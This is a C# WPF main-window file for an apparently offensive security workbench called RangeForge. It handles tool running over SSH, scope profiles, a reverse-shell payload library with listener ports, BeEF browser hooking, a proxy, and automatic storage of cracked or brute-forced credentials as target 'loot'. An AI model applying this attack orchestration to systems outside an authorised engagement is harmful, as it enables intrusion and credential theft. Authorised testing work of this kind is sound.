using System.Collections.ObjectModel;
using System.IO;
using System.Windows;
using System.Windows.Controls;
using System.Windows.Data;
using System.Windows.Media;
using RangeForge.App.Services;
using RangeForge.Core.Abstractions;
using RangeForge.Core.Models;
using RangeForge.Core.Scope;
using RangeForge.Data;
using RangeForge.Execution;
using RangeForge.Execution.Beef;
using RangeForge.Execution.Proxy;
using RangeForge.Plugins;
using RangeForge.Plugins.Manifest;

namespace RangeForge.App;

public partial class MainWindow : Window
{
    private AppConfig _cfg = new();
    private ToolRegistry _registry = new();
    private readonly FormBuilder _formBuilder = new();
    private ITool? _selectedTool;

    private RangeForgeDb? _db;
    private ScopeRepository? _scopeRepo;
    private JobRepository? _jobRepo;
    private DocMetaRepository? _docMetaRepo;
    private WordlistRepository? _wordlistRepo;
    private AssetRepository? _assetRepo;
    private ScheduleRepository? _schedRepo;
    private System.Windows.Threading.DispatcherTimer? _schedTimer;
    private ProxyHistoryRepository? _proxyHistoryRepo;
    private readonly ObservableCollection<MatchReplaceRule> _proxyRules = new();
    private BeefServer? _beef;
    private BeefRepository? _beefRepo;
    private System.Windows.Threading.DispatcherTimer? _beefTimer;
    private TargetRepository? _targetRepo;
    private string? _activeTarget;
    private List<ScopeProfile> _profiles = new();

    private CancellationTokenSource? _cts;
    private string _repoRoot = "";
    private ToolRun? _lastRun;
    private string? _lastExecutor;
    private readonly Notifier _notifier = new();

    private List<GpuDevice> _gpuDevices = new();
    private bool _gpuCudaMode = true;

    private RangeForge.Execution.SshShellSession? _term;
    // Minimal terminal line-discipline so interactive shells (zsh + syntax highlighting) that
    // redraw the current line via CR/backspace render cleanly instead of appending duplicates.
    private readonly System.Text.StringBuilder _termLine = new();
    private int _termCol;
    private int _termShown;

    private readonly ObservableCollection<DocEntry> _docItems = new();
    private ListCollectionView? _docsView;
    private DocEntry? _currentDoc;
    private List<string> _wordlistNames = new();

    private readonly ObservableCollection<ToolListItem> _toolItems = new();
    private ListCollectionView? _toolView;

    /// <summary>View-model row for the searchable/groupable tool list.</summary>
    public sealed class ToolListItem
    {
        public required ITool Tool { get; init; }
        public string Name => Tool.Metadata.Name;
        public string Category => Tool.Metadata.Category.ToString();
        public string Runner => Tool.Metadata.Runner;
        public string Tags => Tool.Metadata.Tags.Count == 0 ? "" : string.Join(" · ", Tool.Metadata.Tags);
        public string SearchBlob =>
            (Name + " " + Category + " " + Runner + " " + string.Join(" ", Tool.Metadata.Tags)).ToLowerInvariant();
    }

    public MainWindow()
    {
        InitializeComponent();
        Loaded += OnLoaded;
        _notifier.Init();
        GuidedToolCombo.ItemsSource = GuidedToolDocs.All;
        GuidedToolCombo.SelectedIndex = 0;
        Closed += (_, _) => { _notifier.Dispose(); _term?.Dispose(); };
    }

    private bool _loaded;
    private async void OnLoaded(object sender, RoutedEventArgs e)
    {
        if (_loaded) return;   // WPF Loaded can fire more than once; init + RefreshTools must run once
        _loaded = true;
        _repoRoot = FindRepoRoot();
        _cfg = AppConfig.Load();

        RefreshTools();
        LoadSettingsIntoUi();
        await RefreshDocsAsync();

        SiteTree.ItemsSource = _siteRoots;
        IssuesGrid.ItemsSource = _passiveIssues;
        foreach (var r in _cfg.ProxyRules) _proxyRules.Add(r);
        RuleTargetCol.ItemsSource = new[] { "ReqUrl", "ReqHeader", "ReqBody", "RespBody" };
        RulesGrid.ItemsSource = _proxyRules;
        BeefAutorun.IsChecked = _cfg.BeefAutorunEnabled;
        BeefAutorunJs.Text = _cfg.BeefAutorunJs;

        PlLhost.Text = _cfg.AttackIp;
        PlLport.Text = string.IsNullOrWhiteSpace(_cfg.AttackLport) ? "4444" : _cfg.AttackLport;
        UpdateLhostBadge();
        _plView = new ListCollectionView(PayloadLibrary.All) { Filter = FilterPayload };
        _plView.GroupDescriptions.Add(new PropertyGroupDescription(nameof(Payload.Category)));
        PlList.ItemsSource = _plView;
        LsnGrid.ItemsSource = _listeners;
        RefreshPayloadHosts();
        await LoadRmmAsync();   // shows configured hosts even before SQL connects

        if (!string.IsNullOrWhiteSpace(_cfg.SqlServer))
            await TryInitDbAsync();
        else
            SetSqlBadge(false, "SQL: not configured");
    }

    private void SetSqlBadge(bool connected, string text)
    {
        SqlBadge.Text = text;
        SqlBadge.Foreground = new SolidColorBrush(connected
            ? Color.FromRgb(0x4A, 0xD9, 0x66) : Color.FromRgb(0xFF, 0x6B, 0x6B));
        SqlBadgeBorder.Background = new SolidColorBrush(connected
            ? Color.FromRgb(0x1E, 0x33, 0x24) : Color.FromRgb(0x3A, 0x24, 0x26));
    }

    // ---------------- DB init ----------------

    private async Task TryInitDbAsync()
    {
        try
        {
            _db = new RangeForgeDb(_cfg.BuildConnectionString());
            if (await _db.TestAsync())
            {
                _scopeRepo = new ScopeRepository(_db);
                _jobRepo = new JobRepository(_db);
                _docMetaRepo = new DocMetaRepository(_db);
                _wordlistRepo = new WordlistRepository(_db);
                _assetRepo = new AssetRepository(_db);
                _schedRepo = new ScheduleRepository(_db);
                _proxyHistoryRepo = new ProxyHistoryRepository(_db);
                _beefRepo = new BeefRepository(_db);
                _targetRepo = new TargetRepository(_db);
                try { await _docMetaRepo.EnsureAsync(); await _wordlistRepo.EnsureAsync(); await _assetRepo.EnsureAsync(); await _schedRepo.EnsureAsync(); await _proxyHistoryRepo.EnsureAsync(); await _beefRepo.EnsureAsync(); await _targetRepo.EnsureAsync(); }
                catch (Exception ex) { AppendOutput("[db] ensure tables: " + ex.Message); }
                SetSqlBadge(true, $"SQL: connected · {_cfg.SqlDatabase}");
                await LoadScopeAsync();
                await RefreshDocsAsync();
                await LoadWordlistsAsync();
                await LoadRmmAsync();
                await LoadHistoryAsync();
                await LoadSchedulesAsync();
                StartScheduler();
                await LoadTargetsAsync();
                await LoadDashboardAsync();
            }
            else
            {
                _db = null;
                SetSqlBadge(false, "SQL: not connected");
            }
        }
        catch (Exception ex)
        {
            _db = null;
            SetSqlBadge(false, "SQL: error");
            AppendOutput("[db] " + ex.Message);
        }
    }

    // ---------------- RUN tab ----------------

    private string PluginsRoot => Path.Combine(_repoRoot, "plugins");

    private void RefreshTools()
    {
        _registry = new ToolRegistry();
        _registry.LoadBuiltins();
        var errs = _registry.LoadFromDirectory(PluginsRoot);

        _toolItems.Clear();
        foreach (var t in _registry.Tools) _toolItems.Add(new ToolListItem { Tool = t });

        if (_toolView is null)
        {
            _toolView = new ListCollectionView(_toolItems) { Filter = FilterTool };
            ToolList.ItemsSource = _toolView;
            ApplyGrouping();
        }
        else _toolView.Refresh();

        _selectedTool = null;
        if (errs.Count > 0) AppendOutput("[plugins] " + string.Join("\n[plugins] ", errs));
    }

    private bool FilterTool(object o)
    {
        if (o is not ToolListItem it) return false;
        var q = SearchBox.Text?.Trim().ToLowerInvariant();
        if (string.IsNullOrEmpty(q)) return true;
        foreach (var term in q.Split(' ', StringSplitOptions.RemoveEmptyEntries))
            if (!it.SearchBlob.Contains(term)) return false;   // all terms must match
        return true;
    }

    private void SearchBox_TextChanged(object sender, TextChangedEventArgs e) => _toolView?.Refresh();

    private void ApplyGrouping()
    {
        if (_toolView is null) return;
        _toolView.GroupDescriptions.Clear();
        var mode = (GroupByCombo.SelectedItem as ComboBoxItem)?.Content?.ToString() ?? "Category";
        if (mode == "Category")
            _toolView.GroupDescriptions.Add(new PropertyGroupDescription(nameof(ToolListItem.Category)));
        else if (mode == "Runner")
            _toolView.GroupDescriptions.Add(new PropertyGroupDescription(nameof(ToolListItem.Runner)));
        // "None" => no grouping
    }

    private void GroupBy_Changed(object sender, SelectionChangedEventArgs e) => ApplyGrouping();

    private void AddTool_Click(object sender, RoutedEventArgs e)
    {
        var editor = new ToolEditorWindow(PluginsRoot) { Owner = this };
        if (editor.ShowDialog() == true)
        {
            RefreshTools();
            AppendOutput($"[plugins] Added tool: {editor.CreatedFolder}");
        }
    }

    private void EditTool_Click(object sender, RoutedEventArgs e)
    {
        if (ToolList.SelectedItem is not ToolListItem item)
        { MessageBox.Show("Select a tool to edit."); return; }

        var manifestPath = Path.Combine(PluginsRoot, item.Tool.Metadata.Id, "tool.json");
        if (!File.Exists(manifestPath))
        { MessageBox.Show($"'{item.Name}' is a built-in tool — it has no editable script/manifest."); return; }

        try
        {
            var manifest = ToolManifest.Load(manifestPath);
            var editor = new ToolEditorWindow(PluginsRoot, manifest) { Owner = this };
            if (editor.ShowDialog() == true)
            {
                RefreshTools();
                AppendOutput($"[plugins] Updated: {item.Name}");
            }
        }
        catch (Exception ex) { MessageBox.Show("Could not open editor: " + ex.Message); }
    }

    private void ReloadTools_Click(object sender, RoutedEventArgs e)
    {
        RefreshTools();
        AppendOutput($"[plugins] Reloaded — {_registry.Tools.Count} tools.");
    }

    private void OpenPluginsFolder_Click(object sender, RoutedEventArgs e)
    {
        Directory.CreateDirectory(PluginsRoot);
        System.Diagnostics.Process.Start(new System.Diagnostics.ProcessStartInfo("explorer.exe", PluginsRoot));
    }

    private void ToolList_SelectionChanged(object sender, SelectionChangedEventArgs e)
    {
        if (ToolList.SelectedItem is not ToolListItem item) return;
        _selectedTool = item.Tool;
        ToolTitle.Text = _selectedTool.Metadata.Name;
        ToolDesc.Text = _selectedTool.Metadata.Description ?? "";
        _formBuilder.WordlistNames = _wordlistNames;
        FormHost.Child = _formBuilder.Build(_selectedTool.Parameters);
        if (_selectedTool.Metadata.DefaultExecutor == ExecutorKind.Ssh && _cfg.SshHosts.Count > 0)
            ExecutorCombo.SelectedItem = _cfg.SshHosts[0].Name;
        else
            ExecutorCombo.SelectedItem = ToolRunner.LocalName;
    }

    private void PopulateExecutorCombo()
    {
        var prev = ExecutorCombo.SelectedItem as string;
        ExecutorCombo.Items.Clear();
        ExecutorCombo.Items.Add(ToolRunner.LocalName);
        foreach (var h in _cfg.SshHosts) ExecutorCombo.Items.Add(h.Name);
        ExecutorCombo.SelectedItem = prev is not null && ExecutorCombo.Items.Contains(prev) ? prev : ToolRunner.LocalName;

        // Nmap builder host list (Local + hosts); default to first SSH host if any
        var nprev = NmapHost.SelectedItem as string;
        NmapHost.Items.Clear();
        NmapHost.Items.Add(ToolRunner.LocalName);
        foreach (var h in _cfg.SshHosts) NmapHost.Items.Add(h.Name);
        NmapHost.SelectedItem = nprev is not null && NmapHost.Items.Contains(nprev) ? nprev
            : (_cfg.SshHosts.FirstOrDefault(h => h.Kind == "ssh")?.Name ?? ToolRunner.LocalName);

        // Kali Toolkit terminal — SSH hosts only (no Local; it's a Kali shell)
        var tprev = TermHostCombo.SelectedItem as string;
        TermHostCombo.Items.Clear();
        foreach (var h in _cfg.SshHosts) TermHostCombo.Items.Add(h.Name);
        TermHostCombo.SelectedItem = tprev is not null && TermHostCombo.Items.Contains(tprev) ? tprev
            : (_cfg.SshHosts.FirstOrDefault(h => h.Kind == "ssh")?.Name ?? _cfg.SshHosts.FirstOrDefault()?.Name);

        // GPU detection host list (Local + hosts); default Local (where the operator's own GPU lives)
        var gprev = GpuHostCombo.SelectedItem as string;
        GpuHostCombo.Items.Clear();
        GpuHostCombo.Items.Add(ToolRunner.LocalName);
        foreach (var h in _cfg.SshHosts) GpuHostCombo.Items.Add(h.Name);
        GpuHostCombo.SelectedItem = gprev is not null && GpuHostCombo.Items.Contains(gprev) ? gprev : ToolRunner.LocalName;
    }

    private async void RunButton_Click(object sender, RoutedEventArgs e)
    {
        if (_selectedTool is null) { MessageBox.Show("Select a tool first."); return; }

        var values = _formBuilder.ReadValues();
        var missing = _selectedTool.Parameters
            .Where(p => p.Required && string.IsNullOrWhiteSpace(values.TryGetValue(p.Key, out var v) ? v : null))
            .Select(p => p.Label).ToList();
        if (missing.Count > 0) { MessageBox.Show("Required: " + string.Join(", ", missing)); return; }

        var executorName = ExecutorCombo.SelectedItem as string ?? ToolRunner.LocalName;
        if (!string.Equals(executorName, ToolRunner.LocalName, StringComparison.OrdinalIgnoreCase)
            && _cfg.FindHost(executorName) is null)
        { MessageBox.Show("That SSH host isn't configured. Add it in Settings first."); return; }

        OutputBox.Clear();
        FindingsGrid.ItemsSource = null;
        SetRunning(true);
        _cts = new CancellationTokenSource();

        var progress = new Progress<string>(AppendOutput);
        var runner = new ToolRunner(_cfg, _scopeRepo, _jobRepo, _wordlistRepo);
        try
        {
            var outcome = await runner.RunAsync(_selectedTool, values, executorName, progress, _cts.Token);
            if (!outcome.Started)
                AppendOutput("\n=== BLOCKED ===\n" + outcome.BlockReason);
            else if (outcome.Run is not null)
            {
                FindingsGrid.ItemsSource = outcome.Run.Findings;
                _lastRun = outcome.Run;
                _lastExecutor = executorName;
                ReportButton.IsEnabled = true;
                AppendOutput($"\n=== done (exit {outcome.Run.ExitCode}, {outcome.Run.Findings.Count} findings) ===");
                var crit = outcome.Run.Findings.Count(f => f.Severity is Severity.Critical or Severity.High);
                if (crit > 0)
                    _notifier.Notify($"{crit} critical/high finding(s)",
                        $"{_selectedTool?.Metadata.Id ?? "tool"} on {outcome.Run.Findings.FirstOrDefault(f => f.Severity is Severity.Critical or Severity.High)?.Target ?? "target"}",
                        warning: true);
                await AutoLoot(outcome.Run.Findings);
            }
        }
        finally { SetRunning(false); _cts = null; }
    }

    private void CancelButton_Click(object sender, RoutedEventArgs e) => _cts?.Cancel();

    // #1 auto-loot: credential findings (cracked hashes, valid logins) -> target's loot.
    private async Task AutoLoot(IReadOnlyList<Finding> findings)
    {
        if (_targetRepo is null) return;
        var creds = findings.Where(f => f.Category == "Credential"
            || f.Source is "hashcat" or "john" or "hydra" or "crackmapexec").ToList();
        if (creds.Count == 0) return;

        var targets = await _targetRepo.ListAsync();
        int added = 0;
        foreach (var f in creds)
        {
            // match the finding's host to a target, else fall back to the active target
            var tr = targets.FirstOrDefault(t => !string.IsNullOrEmpty(f.Target) &&
                        (f.Target == t.Address || f.Target!.StartsWith(t.Address + ":") || f.Target!.StartsWith(t.Address + "/")))
                     ?? targets.FirstOrDefault(t => t.Address == _activeTarget);
            if (tr is null) continue;

            var value = f.Description ?? f.Title;
            var existing = await _targetRepo.ListLootAsync(tr.Id);
            if (existing.Any(l => l.Value == value)) continue;   // dedupe
            var type = f.Source is "hashcat" or "john" ? "cred" : "cred";
            await _targetRepo.AddLootAsync(tr.Id, type, value, $"auto ({f.Source})");
            added++;
        }
        if (added > 0)
        {
            AppendOutput($"[auto-loot] captured {added} credential(s) to target workspace");
            if (TgtGrid.SelectedItem is TargetRow sel) LootGrid.ItemsSource = await _targetRepo.ListLootAsync(sel.Id);
        }
    }

    private void SaveReport_Click(object sender, RoutedEventArgs e)
    {
        if (_lastRun is null || _selectedTool is null) { MessageBox.Show("Run a tool first."); return; }
        try
        {
            var outDir = Path.Combine(_repoRoot, "reports", "out");
            var target = ToolRunner.ResolveTarget(_selectedTool, _formBuilder.ReadValues());
            var path = ReportGenerator.Build(_selectedTool.Metadata.Name, target, _lastExecutor,
                _lastRun.Findings, outDir);
            AppendOutput($"[report] {path}");
            System.Diagnostics.Process.Start(new System.Diagnostics.ProcessStartInfo(path) { UseShellExecute = true });
        }
        catch (Exception ex) { MessageBox.Show("Report failed: " + ex.Message); }
    }

    private void SetRunning(bool running)
    {
        RunButton.IsEnabled = !running;
        CancelButton.IsEnabled = running;
    }

    private void AppendOutput(string line)
    {
        Dispatcher.Invoke(() =>
        {
            OutputBox.AppendText(line + "\n");
            OutputBox.ScrollToEnd();
        });
    }

    // ---------------- SCOPE tab ----------------

    private async Task LoadScopeAsync()
    {
        if (_scopeRepo is null) return;
        _profiles = await _scopeRepo.GetAllAsync();
        ProfileCombo.Items.Clear();
        foreach (var p in _profiles) ProfileCombo.Items.Add(p.Name + (p.IsActive ? "  (active)" : ""));
        var active = _profiles.FirstOrDefault(p => p.IsActive);
        if (active != null)
        {
            ProfileCombo.SelectedIndex = _profiles.IndexOf(active);
            ScopeBadge.Text = "● scope: " + active.Name;
        }
    }

    private void ProfileCombo_SelectionChanged(object sender, SelectionChangedEventArgs e)
    {
        var idx = ProfileCombo.SelectedIndex;
        if (idx < 0 || idx >= _profiles.Count) return;
        ScopeGrid.ItemsSource = null;
        ScopeGrid.ItemsSource = _profiles[idx].Entries;
    }

    private async void SetActive_Click(object sender, RoutedEventArgs e)
    {
        var idx = ProfileCombo.SelectedIndex;
        if (_scopeRepo is null || idx < 0 || idx >= _profiles.Count) return;
        await _scopeRepo.SetActiveAsync(_profiles[idx].Id);
        await LoadScopeAsync();
    }

    private async void ReloadScope_Click(object sender, RoutedEventArgs e) => await LoadScopeAsync();

    private async void AddEntry_Click(object sender, RoutedEventArgs e)
    {
        var idx = ProfileCombo.SelectedIndex;
        if (_scopeRepo is null || idx < 0 || idx >= _profiles.Count) { MessageBox.Show("Configure SQL + pick a profile."); return; }
        var type = (EntryTypeCombo.SelectedItem as ComboBoxItem)?.Content?.ToString() ?? "cidr";
        var val = EntryValueBox.Text.Trim();
        if (val.Length == 0) return;
        await _scopeRepo.AddEntryAsync(_profiles[idx].Id, type, val,
            string.IsNullOrWhiteSpace(EntryNoteBox.Text) ? null : EntryNoteBox.Text.Trim());
        EntryValueBox.Clear(); EntryNoteBox.Clear();
        await LoadScopeAsync();
        ProfileCombo.SelectedIndex = idx;
    }

    private async void RemoveEntry_Click(object sender, RoutedEventArgs e)
    {
        if (_scopeRepo is null || ScopeGrid.SelectedItem is not ScopeEntry entry) return;
        await _scopeRepo.RemoveEntryAsync(entry.Id);
        var idx = ProfileCombo.SelectedIndex;
        await LoadScopeAsync();
        ProfileCombo.SelectedIndex = idx;
    }

    private async void ScopeImport_Click(object sender, RoutedEventArgs e)
    {
        var idx = ProfileCombo.SelectedIndex;
        if (_scopeRepo is null || idx < 0 || idx >= _profiles.Count)
        { MessageBox.Show("Connect SQL + pick a profile to import into."); return; }

        var text = Prompt.Show(this, "Import scope",
            "Paste in-scope items (one per line). CIDRs (10.0.0.0/8) become 'cidr',\n" +
            "everything else becomes 'domain'. Wildcards like *.example.com are supported.\n" +
            "Lines starting with # and blank lines are ignored.", "", multiline: true);
        if (string.IsNullOrWhiteSpace(text)) return;

        int added = 0;
        foreach (var raw in text.Replace("\r", "").Split('\n'))
        {
            var line = raw.Trim();
            if (line.Length == 0 || line.StartsWith('#')) continue;
            // strip scheme/path if a URL was pasted
            if (line.Contains("://") && Uri.TryCreate(line, UriKind.Absolute, out var u)) line = u.Host;
            var type = System.Text.RegularExpressions.Regex.IsMatch(line, @"/\d{1,2}$") ? "cidr" : "domain";
            try { await _scopeRepo.AddEntryAsync(_profiles[idx].Id, type, line, "imported"); added++; }
            catch { }
        }
        await LoadScopeAsync();
        ProfileCombo.SelectedIndex = idx;
        MessageBox.Show($"Imported {added} scope entr(ies) into '{_profiles[idx].Name}'.");
    }

    // ---------------- SETTINGS tab ----------------

    private void LoadSettingsIntoUi()
    {
        SqlServerBox.Text = _cfg.SqlServer;
        SqlDbBox.Text = _cfg.SqlDatabase;
        SqlIntegratedCheck.IsChecked = _cfg.SqlIntegratedSecurity;
        SqlUserBox.Text = _cfg.SqlUser;
        SqlPassBox.Password = _cfg.SqlPassword;
        RemoteRootBox.Text = _cfg.RemotePluginRoot;
        UpdateSourceBox.Text = _cfg.UpdateSource;
        UpdateDefaultHint.Text = $"Default when blank: {Updater.DefaultManifestUrl}  (current version: {Updater.CurrentVersion})";
        RefreshHostsGrid();
        PopulateExecutorCombo();
        OsintNumverifyBox.Text = _cfg.OsintKeys.GetValueOrDefault("numverify", "");
        OsintShodanBox.Text = _cfg.OsintKeys.GetValueOrDefault("shodan", "");
        OsintCensysIdBox.Text = _cfg.OsintKeys.GetValueOrDefault("censys_id", "");
        OsintCensysSecretBox.Text = _cfg.OsintKeys.GetValueOrDefault("censys_secret", "");
        _gpuCudaMode = _cfg.GpuIgnoreOpenCL;
        GpuStatus.Text = string.IsNullOrWhiteSpace(_cfg.SelectedGpuIds)
            ? "No GPUs selected — click Detect GPUs."
            : $"Saved: device(s) {_cfg.SelectedGpuIds}{(_cfg.GpuIgnoreOpenCL ? " (CUDA)" : "")}. Click Detect GPUs to change.";
    }

    private void ReadSettingsFromUi()
    {
        _cfg.SqlServer = SqlServerBox.Text.Trim();
        _cfg.SqlDatabase = string.IsNullOrWhiteSpace(SqlDbBox.Text) ? "RangeForge" : SqlDbBox.Text.Trim();
        _cfg.SqlIntegratedSecurity = SqlIntegratedCheck.IsChecked == true;
        _cfg.SqlUser = SqlUserBox.Text.Trim();
        _cfg.SqlPassword = SqlPassBox.Password;
        _cfg.RemotePluginRoot = string.IsNullOrWhiteSpace(RemoteRootBox.Text) ? "~/rangeforge" : RemoteRootBox.Text.Trim();
        _cfg.UpdateSource = UpdateSourceBox.Text.Trim();

        void SetKey(string k, string v) { if (string.IsNullOrWhiteSpace(v)) _cfg.OsintKeys.Remove(k); else _cfg.OsintKeys[k] = v.Trim(); }
        SetKey("numverify", OsintNumverifyBox.Text);
        SetKey("shodan", OsintShodanBox.Text);
        SetKey("censys_id", OsintCensysIdBox.Text);
        SetKey("censys_secret", OsintCensysSecretBox.Text);

        // GPU selection: only overwrite once a detection has populated the grid this session.
        GpuGrid.CommitEdit(DataGridEditingUnit.Row, true);
        if (_gpuDevices.Count > 0)
        {
            _cfg.SelectedGpuIds = string.Join(",", _gpuDevices.Where(d => d.Selected).Select(d => d.Id));
            _cfg.GpuIgnoreOpenCL = _gpuCudaMode;
        }
    }

    private void RefreshHostsGrid()
    {
        HostsGrid.ItemsSource = null;
        HostsGrid.ItemsSource = _cfg.SshHosts;
    }

    private SshHostConfig HostFromFields() => new()
    {
        Name = SshNameBox.Text.Trim(),
        Kind = (SshKindCombo.SelectedItem as ComboBoxItem)?.Content?.ToString() ?? "ssh",
        Host = SshHostBox.Text.Trim(),
        Port = int.TryParse(SshPortBox.Text, out var p) ? p : 22,
        Username = SshUserBox.Text.Trim(),
        AuthMethod = (SshAuthCombo.SelectedItem as ComboBoxItem)?.Content?.ToString() ?? "password",
        PrivateKeyPath = string.IsNullOrWhiteSpace(SshKeyPathBox.Text) ? null : SshKeyPathBox.Text.Trim(),
        Password = SshPassBox.Password,
        KeyPassphrase = SshKeyPassBox.Password
    };

    private void HostsGrid_SelectionChanged(object sender, SelectionChangedEventArgs e)
    {
        if (HostsGrid.SelectedItem is not SshHostConfig h) return;
        SshNameBox.Text = h.Name;
        foreach (ComboBoxItem it in SshKindCombo.Items)
            if ((it.Content?.ToString() ?? "") == h.Kind) SshKindCombo.SelectedItem = it;
        SshHostBox.Text = h.Host;
        SshPortBox.Text = h.Port.ToString();
        SshUserBox.Text = h.Username;
        foreach (ComboBoxItem it in SshAuthCombo.Items)
            if ((it.Content?.ToString() ?? "") == h.AuthMethod) SshAuthCombo.SelectedItem = it;
        SshKeyPathBox.Text = h.PrivateKeyPath ?? "";
        SshPassBox.Password = h.Password;
        SshKeyPassBox.Password = h.KeyPassphrase;
    }

    private void AddUpdateHost_Click(object sender, RoutedEventArgs e)
    {
        var h = HostFromFields();
        if (string.IsNullOrWhiteSpace(h.Name) || string.IsNullOrWhiteSpace(h.Host))
        { SetSettingsStatus(false, "Host needs at least a Name and Host/IP."); return; }

        var existing = _cfg.FindHost(h.Name);
        if (existing is not null)
        {
            existing.Kind = h.Kind;
            existing.Host = h.Host; existing.Port = h.Port; existing.Username = h.Username;
            existing.AuthMethod = h.AuthMethod; existing.PrivateKeyPath = h.PrivateKeyPath;
            existing.Password = h.Password; existing.KeyPassphrase = h.KeyPassphrase;
        }
        else _cfg.SshHosts.Add(h);

        _cfg.Save();
        RefreshHostsGrid();
        PopulateExecutorCombo();
        RefreshPayloadHosts();
        SetSettingsStatus(true, $"Host '{h.Name}' saved (secrets DPAPI-encrypted).");
    }

    private void RemoveHost_Click(object sender, RoutedEventArgs e)
    {
        if (HostsGrid.SelectedItem is not SshHostConfig h)
        { SetSettingsStatus(false, "Select a host in the list to remove."); return; }
        _cfg.SshHosts.Remove(h);
        _cfg.Save();
        RefreshHostsGrid();
        PopulateExecutorCombo();
        SetSettingsStatus(true, $"Removed '{h.Name}'.");
    }

    private async void DeployPlugins_Click(object sender, RoutedEventArgs e)
    {
        var h = HostsGrid.SelectedItem as SshHostConfig ?? _cfg.FindHost(HostFromFields().Name);
        if (h is null) { SetSettingsStatus(false, "Select a saved host to deploy to."); return; }

        SetSettingsStatus(true, $"Deploying plugins to {h.Name}…");
        try
        {
            var deployer = new SshDeployer(new SshSettings
            {
                Host = h.Host, Port = h.Port, Username = h.Username,
                Password = h.AuthMethod == "password" ? h.Password : null,
                PrivateKeyPath = h.AuthMethod == "key" ? h.PrivateKeyPath : null,
                PrivateKeyPassphrase = h.KeyPassphrase
            });
            var n = await deployer.DeployAsync(PluginsRoot, _cfg.RemotePluginRoot,
                new Progress<string>(AppendOutput));
            SetSettingsStatus(true, $"Deployed {n} file(s) to {h.Name}:{_cfg.RemotePluginRoot}.");
        }
        catch (Exception ex) { SetSettingsStatus(false, "Deploy failed: " + ex.Message); }
    }

    private void ClearHostFields_Click(object sender, RoutedEventArgs e)
    {
        SshNameBox.Clear(); SshHostBox.Clear(); SshUserBox.Clear(); SshPortBox.Text = "22";
        SshKeyPathBox.Clear(); SshPassBox.Clear(); SshKeyPassBox.Clear();
        HostsGrid.SelectedItem = null;
    }

    private void SetSettingsStatus(bool ok, string text)
    {
        SettingsStatus.Text = (ok ? "✔ " : "✘ ") + text;
        SettingsStatus.Foreground = ok ? Brushes.LightGreen : Brushes.Salmon;
    }

    private void SqlIntegrated_Toggle(object sender, RoutedEventArgs e)
    {
        bool integrated = SqlIntegratedCheck.IsChecked == true;
        SqlUserBox.IsEnabled = !integrated;
        SqlPassBox.IsEnabled = !integrated;
    }

    private void SshAuth_Changed(object sender, SelectionChangedEventArgs e) { /* both fields stay visible */ }

    private async void TestSql_Click(object sender, RoutedEventArgs e)
    {
        ReadSettingsFromUi();
        SettingsStatus.Text = "Testing SQL…";
        SettingsStatus.Foreground = Brushes.Gainsboro;
        try
        {
            var db = new RangeForgeDb(_cfg.BuildConnectionString());
            if (await db.TestAsync())
            {
                SettingsStatus.Text = "✔ SQL connection OK.";
                SettingsStatus.Foreground = Brushes.LightGreen;
                await TryInitDbAsync();   // wire repos + light the header badge green
            }
            else
            {
                SettingsStatus.Text = "✘ Could not connect (server reachable but auth/DB failed).";
                SettingsStatus.Foreground = Brushes.Salmon;
                SetSqlBadge(false, "SQL: not connected");
            }
        }
        catch (Exception ex)
        {
            SettingsStatus.Text = "✘ " + ex.Message;
            SettingsStatus.Foreground = Brushes.Salmon;
            SetSqlBadge(false, "SQL: error");
        }
    }

    private async void InitSchema_Click(object sender, RoutedEventArgs e)
    {
        ReadSettingsFromUi();
        var schemaPath = Path.Combine(_repoRoot, "db", "schema.sql");
        if (!File.Exists(schemaPath)) { SettingsStatus.Text = "✘ schema.sql not found at " + schemaPath; return; }
        SettingsStatus.Text = "Creating/updating schema…";
        try
        {
            // Connect to master so the CREATE DATABASE batch works on first run.
            var master = new RangeForgeDb(_cfg.BuildMasterConnectionString());
            await master.InitializeAsync(schemaPath);
            SettingsStatus.Text = "✔ Schema ready.";
            await TryInitDbAsync();
        }
        catch (Exception ex) { SettingsStatus.Text = "✘ " + ex.Message; }
    }

    private async void TestSsh_Click(object sender, RoutedEventArgs e)
    {
        var h = HostFromFields();
        if (string.IsNullOrWhiteSpace(h.Host))
        { SetSettingsStatus(false, "Enter host fields (or select a host) to test."); return; }

        SettingsStatus.Text = $"Testing {h.Kind} to {h.Username}@{h.Host}…";
        SettingsStatus.Foreground = Brushes.Gainsboro;
        try
        {
            var exec = ExecutorFactory.Build(h);
            if (await exec.TestConnectionAsync())
            {
                var probe = h.Kind == "winrm" ? "hostname" : "echo \"$(whoami)@$(hostname)\"";
                var r = await exec.RunAsync(probe);
                SetSettingsStatus(true, $"{h.Kind.ToUpper()} OK — {r.StdOut.Replace("\n", " ").Trim()}");
            }
            else SetSettingsStatus(false, $"{h.Kind} failed (auth or host unreachable).");
        }
        catch (Exception ex) { SetSettingsStatus(false, ex.Message); }
    }

    private async void SaveSettings_Click(object sender, RoutedEventArgs e)
    {
        ReadSettingsFromUi();
        _cfg.Save();
        SetSettingsStatus(true, "Saved (secrets encrypted with DPAPI).");
        PopulateExecutorCombo();
        if (!string.IsNullOrWhiteSpace(_cfg.SqlServer)) await TryInitDbAsync();
    }

    private async void DetectGpus_Click(object sender, RoutedEventArgs e)
    {
        var hostName = GpuHostCombo.SelectedItem as string ?? ToolRunner.LocalName;
        GpuStatus.Text = $"detecting on {hostName}…";
        GpuGrid.ItemsSource = null;
        try
        {
            var exec = new ToolRunner(_cfg, _scopeRepo, _jobRepo, _wordlistRepo).BuildExecutor(hostName);
            var res = await GpuDetector.DetectAsync(exec);
            _gpuCudaMode = res.CudaMode;

            // pre-check whatever was previously saved
            var saved = (_cfg.SelectedGpuIds ?? "")
                .Split(',', StringSplitOptions.RemoveEmptyEntries | StringSplitOptions.TrimEntries)
                .ToHashSet();
            foreach (var d in res.Devices) d.Selected = saved.Contains(d.Id.ToString());

            _gpuDevices = res.Devices;
            GpuGrid.ItemsSource = _gpuDevices;
            GpuStatus.Text = res.Devices.Count > 0
                ? $"{res.Devices.Count} device(s) found. {res.Notes}  Check the ones to use, then Save Settings."
                : res.Notes;
        }
        catch (Exception ex) { GpuStatus.Text = "detect failed: " + ex.Message; }
    }

    // ---------------- DOCS tab ----------------

    private IEnumerable<string> DocsRoots()
    {
        yield return Path.Combine(_repoRoot, "docs");
        foreach (var r in _cfg.DocsRoots) yield return r;
    }

    private async Task RefreshDocsAsync()
    {
        var entries = DocsIndex.Scan(DocsRoots());

        Dictionary<string, DocMeta>? meta = null;
        if (_docMetaRepo is not null)
        {
            try { meta = await _docMetaRepo.LoadAllAsync(); }
            catch (Exception ex) { AppendOutput("[docs] meta load: " + ex.Message); }
        }
